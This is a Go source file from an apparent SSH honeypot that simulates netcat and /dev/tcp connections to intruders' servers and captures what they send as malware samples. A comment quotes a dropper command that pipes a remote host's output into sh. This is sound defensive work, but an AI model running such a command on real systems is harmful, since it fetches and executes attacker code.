package holodeck

import (
	"context"
	"errors"
	"io"
	"net"
	"net/netip"
	"os"
	"path"
	"strconv"
	"strings"
	"syscall"
	"time"

	"k8s.io/klog/v2"

	"github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/store"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

// Dialer opens the outbound TCP connections programs such as nc make, and
// bounds what is read from one. *fetch.Client is a Dialer that reaches only
// public addresses.
type Dialer interface {
	DialTCP(ctx context.Context, address string) (net.Conn, error)
	Limit() int64
}

// Bounds on one connection to an intruder's server.
const (
	ncTotal     = 2 * time.Minute  // the longest a connection stays open
	ncIdle      = 20 * time.Second // how long a silent server is waited on
	ncMaxOutput = 1 << 20          // bytes of simulated output sent back
	ncMaxInput  = 4 << 10          // bytes of nc's own input sent, enough for a request
)

// ncValueFlags are the nc options, across the OpenBSD, traditional, BusyBox,
// and Nmap variants, that take a value.
var ncValueFlags = map[byte]bool{
	'e': true, 'c': true, 'w': true, 'q': true, 'i': true, 'p': true, 's': true, 'x': true,
	'X': true, 'I': true, 'O': true, 'T': true, 'P': true, 'M': true, 'm': true, 'W': true, 'V': true,
}

// shells are the programs nc -e may start that the simulation runs.
var shells = map[string]bool{"sh": true, "bash": true, "dash": true, "ash": true, "ksh": true, "zsh": true, "busybox": true}

// ncCall is an nc command line in TCP connect mode.
type ncCall struct {
	host, port string
	exec       string // the program -e or -c starts, if any
	verbose    bool
}

// parseNC reads an nc command line. It reports false for anything but an
// outbound TCP connection: listening, UDP, Unix sockets, and port scans
// are left to the general fallback.
func parseNC(args []string) (ncCall, bool) {
	var c ncCall
	var operands []string
	for i := 0; i < len(args); i++ {
		a := args[i]
		switch {
		case a == "--":
			operands = append(operands, args[i+1:]...)
			i = len(args)
		case a == "--exec" || a == "--sh-exec" || a == "-e" || a == "-c":
			if i+1 >= len(args) {
				return c, false
			}
			i++
			c.exec = args[i]
		case strings.HasPrefix(a, "--"):
			if a == "--udp" || a == "--listen" || a == "--unixsock" {
				return c, false
			}
			if a == "--verbose" {
				c.verbose = true
			}
		case len(a) > 1 && a[0] == '-':
			next, ok := c.shortFlags(args, i)
			if !ok {
				return c, false
			}
			i = next
		default:
			operands = append(operands, a)
		}
	}
	if len(operands) != 2 {
		return c, false
	}
	if n, err := strconv.Atoi(operands[1]); err != nil || n < 1 || n > 65535 {
		return c, false
	}
	c.host, c.port = operands[0], operands[1]
	if c.exec != "" {
		prog := strings.Fields(c.exec)
		if len(prog) == 0 || !shells[path.Base(prog[0])] {
			return c, false
		}
	}
	return c, true
}

// shortFlags reads the cluster of single-letter options args[i], such as
// -nv or -e/bin/sh, and returns the index of the last argument it used. It
// reports false for a mode other than a TCP connection, or a missing value.
func (c *ncCall) shortFlags(args []string, i int) (int, bool) {
	a := args[i]
	for j := 1; j < len(a); j++ {
		f := a[j]
		switch {
		case strings.IndexByte("luUzkL", f) >= 0:
			return i, false
		case f == 'v':
			c.verbose = true
		case ncValueFlags[f]:
			val := a[j+1:]
			if val == "" {
				if i+1 >= len(args) {
					return i, false
				}
				i++
				val = args[i]
			}
			if f == 'e' || f == 'c' {
				c.exec = val
			}
			return i, true
		default:
		}
	}
	return i, true
}

// netTool returns the name and arguments of the program in file run as argv,
// looking through busybox to the applet.
func netTool(file string, argv []string) (name string, args []string) {
	if len(argv) == 0 {
		return "", nil
	}
	name = portableBase(file)
	if name != "busybox" {
		return name, argv[1:]
	}
	if applet := portableBase(argv[0]); applet == "nc" || applet == "tftp" || applet == "ftpget" {
		return applet, argv[1:] // run through a link
	}
	if len(argv) == 1 {
		return name, nil
	}
	return portableBase(argv[1]), argv[2:]
}

// netcatHook is the shell's Netcat hook, and runs first for programs
// without a native handler. It runs tftp and ftpget as downloadHook
// describes, and simulates nc connecting to an intruder's
// server, as droppers such as `nc 185.221.64.112 4545|sh` do. It really
// connects, through the public-address guard, and sends nothing but
// simulated output.
//
// Without -e, nc's input, if a pipe or file already holds it, goes to the
// server first, such as a request for a payload. What the server sends is
// nc's output, so a following `| sh` runs it in the simulated shell. With -e or -c, or when nc writes into a
// named pipe that loops back into a shell, the commands the server sends
// run in a simulated shell whose output goes back to the server. Either
// way everything received is kept as a sample for Atomdrift. It reports
// false for nc command lines it does not simulate.
func (h *Holodeck) netcatHook(ctx context.Context, sess *store.Session, proc *shell.Proc) (int, bool) {
	name, args := netTool(proc.Path, proc.Args)
	if name == "tftp" || name == "ftpget" {
		return h.downloadHook(ctx, sess, proc, name, args)
	}
	if !isNetcatName(name) {
		return 0, false
	}
	call, ok := parseNC(args)
	if !ok {
		return 0, false
	}
	conn, err := h.openTCP(ctx, sessionID(sess), proc.Sh.FS, "nc", call.host, call.port)
	if err != nil {
		if call.verbose {
			proc.Errorf("nc: connect to %s port %s (tcp) failed: %v", call.host, call.port, err)
		}
		return 1, true
	}
	defer conn.Close() //nolint:errcheck // Close keeps the sample and reports nothing
	if call.verbose {
		proc.Errorf("Connection to %s %s port [tcp/*] succeeded!", call.host, call.port)
	}
	if call.exec != "" || proc.StdoutFIFO() {
		return proc.Subshell(strings.NewReader(""), conn, conn).RunStream(ctx, conn, nil), true
	}
	// A terminal's or client's input may never end, so it is not waited for.
	if in, ok := proc.Stdin.(interface{ Len() int }); ok && in.Len() > 0 {
		_, _ = io.Copy(conn, io.LimitReader(proc.Stdin, ncMaxInput)) //nolint:errcheck // Write reports no errors
	}
	_, _ = io.Copy(proc.Stdout, conn) //nolint:errcheck // a full pipe is not nc's to report
	return 0, true
}

// Resolver looks names up in DNS. *fetch.Client is a Resolver that returns
// only public addresses.
type Resolver interface {
	LookupHost(ctx context.Context, name string) ([]netip.Addr, error)
}

// wireNet lets sh's programs connect out, through h.net: nc, and bash's
// /dev/tcp redirections, and resolve names, if h.net is also a Resolver.
func (h *Holodeck) wireNet(sh *shell.Shell, sess *store.Session) {
	if r, ok := h.net.(Resolver); ok {
		sh.Resolve = func(ctx context.Context, name string) []netip.Addr {
			addrs, err := r.LookupHost(ctx, name)
			if err != nil {
				klog.Infof("session[%s] lookup name=%q failed: %v", sessionID(sess), name, err)
			}
			return addrs
		}
	}
	sh.Netcat = func(ctx context.Context, p *shell.Proc) (int, bool) {
		return h.netcatHook(ctx, sess, p)
	}
	sh.OpenTCP = func(ctx context.Context, fsys *vfs.FS, host, port string) (io.ReadWriteCloser, error) {
		t, err := h.openTCP(ctx, sessionID(sess), fsys, "bash", host, port)
		if err != nil {
			return nil, err // not a nil *tcpStream in a non-nil interface
		}
		return t, nil
	}
}

// openTCP connects a simulated program, tool, to host:port. It fails as an
// unreachable server would when outbound connections are off, and its
// errors read as strerror(3) does, for the program to print.
func (h *Holodeck) openTCP(ctx context.Context, sid string, fsys *vfs.FS, tool, host, port string) (*tcpStream, error) {
	address := net.JoinHostPort(host, port)
	// The machine refuses a connection to itself at once.
	ip, err := netip.ParseAddr(host)
	local := host == "localhost" || err == nil && (ip.IsLoopback() || ip.IsUnspecified())
	if h.net == nil {
		klog.Infof("session[%s] %s address=%q outbound disabled", sid, tool, address)
		fsys.RecordTransfer(vfs.Transfer{
			Tool:   tool,
			Target: address,
			Status: vfs.OutboundDisabled,
		})
		if local {
			return nil, errConnRefused
		}
		return nil, errConnTimedOut
	}
	start := time.Now()
	ctx, cancel := context.WithTimeout(ctx, ncTotal)
	conn, err := h.net.DialTCP(ctx, address)
	if err != nil {
		cancel()
		klog.Infof("session[%s] %s address=%q connect failed: %v", sid, tool, address, err)
		dialErr := errConnTimedOut
		if local || errors.Is(err, syscall.ECONNREFUSED) {
			dialErr = errConnRefused
		}
		fsys.RecordTransfer(vfs.Transfer{
			Tool:     tool,
			Target:   address,
			Duration: time.Since(start),
			Status:   strings.ToLower(dialErr.Error()),
		})
		return nil, dialErr
	}
	t := &tcpStream{
		conn: conn, fs: fsys, sid: sid, tool: tool, address: address,
		limit: h.net.Limit(), start: start, cancel: cancel, onCapture: h.markTCPFetched,
	}
	// The deadline ends a read blocked on a server that never closes.
	t.stop = context.AfterFunc(ctx, func() { _ = conn.Close() }) //nolint:errcheck // closing ends a blocked read
	return t, nil
}

// The connect(2) failures a program prints, in strerror(3) wording.
var (
	errConnRefused  = errors.New("Connection refused")   //nolint:staticcheck // strerror wording
	errConnTimedOut = errors.New("Connection timed out") //nolint:staticcheck // strerror wording
)

// tcpStream is a simulated program's connection to an intruder's server. A
// read that waits longer than ncIdle ends the stream, what is read and
// written is bounded, and Close keeps what the server sent as a sample.
// Only the session's goroutine uses it.
type tcpStream struct {
	conn      net.Conn
	cancel    context.CancelFunc
	stop      func() bool
	fs        *vfs.FS
	start     time.Time
	sid, tool string
	address   string
	received  []byte
	limit     int64
	sent      int
	end       string // why reading stopped, if not at the end of what the server sent
	partial   bool   // the server was cut off while sending
	closed    bool
	onCapture func(string)
}

// Read reads what the server sends, reporting io.EOF once it closes, falls
// silent, or has sent limit bytes. A server cut off by a lost connection or
// by a limit here sent only part of its data; one that fell silent may just
// not hang up after a whole file, so that is noted but not taken as a cut.
func (t *tcpStream) Read(p []byte) (int, error) {
	room := t.limit - int64(len(t.received))
	if t.closed {
		return 0, io.EOF
	}
	if room <= 0 {
		t.end, t.partial = "size limit", true
		return 0, io.EOF
	}
	if int64(len(p)) > room {
		p = p[:room]
	}
	_ = t.conn.SetReadDeadline(time.Now().Add(ncIdle)) //nolint:errcheck // a failed deadline ends in a read error
	n, err := t.conn.Read(p)
	t.received = append(t.received, p[:n]...)
	switch {
	case err == nil:
		return n, nil
	case errors.Is(err, io.EOF):
	case errors.Is(err, os.ErrDeadlineExceeded):
		t.end = "idle"
	case errors.Is(err, net.ErrClosed):
		t.end, t.partial = "session or time limit", true
	default:
		t.end, t.partial = "connection lost", true
	}
	return n, io.EOF
}

// Write sends simulated output to the server, dropping what is past
// ncMaxOutput or cannot be sent, as nothing a program could report.
func (t *tcpStream) Write(p []byte) (int, error) {
	n := min(len(p), ncMaxOutput-t.sent)
	if t.closed || n <= 0 {
		return len(p), nil
	}
	t.sent += n
	_ = t.conn.SetWriteDeadline(time.Now().Add(ncIdle)) //nolint:errcheck // a failed deadline ends in a write error
	if _, err := t.conn.Write(p[:n]); err != nil {
		t.sent = ncMaxOutput
	}
	return len(p), nil
}

// Close ends the connection and keeps what the server sent as a sample.
func (t *tcpStream) Close() error {
	if t.closed {
		return nil
	}
	t.closed = true
	t.stop()
	t.cancel()
	_ = t.conn.Close() //nolint:errcheck // best-effort close
	remote := t.conn.RemoteAddr().String()
	elapsed := time.Since(t.start)
	klog.Infof("session[%s] %s address=%q remote=%s received=%dB sent=%dB duration=%s end=%q",
		t.sid, t.tool, t.address, remote, len(t.received), t.sent, elapsed.Round(time.Millisecond), t.end)
	t.fs.RecordTransfer(vfs.Transfer{
		Tool:     t.tool,
		Target:   t.address,
		Received: int64(len(t.received)),
		Sent:     int64(t.sent),
		Duration: elapsed,
		Status:   t.end,
	})
	host, port, err := net.SplitHostPort(remote)
	if err != nil {
		host, port, _ = net.SplitHostPort(t.address) //nolint:errcheck // address was joined from host and port
	}
	if len(t.received) > 0 {
		capture := t.fs.CaptureSample
		if t.partial {
			capture = t.fs.CapturePartial
		}
		capture("/dev/tcp/"+host+"/"+port, "tcp://"+net.JoinHostPort(host, port), t.received)
		if len(t.received) > minSampleBytes && t.onCapture != nil {
			t.onCapture(t.address)
		}
	}
	return nil
}
